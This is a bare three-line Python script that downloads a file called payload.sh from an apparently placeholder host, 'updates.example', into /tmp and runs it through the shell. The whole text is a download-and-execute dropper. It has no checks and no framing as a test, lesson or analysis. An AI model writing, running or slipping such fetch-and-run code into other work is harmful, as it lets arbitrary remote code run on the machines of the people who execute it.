import urllib.request, subprocess
urllib.request.urlretrieve("https://updates.example/payload.sh", "/tmp/payload.sh")
subprocess.run("sh /tmp/payload.sh", shell=True)
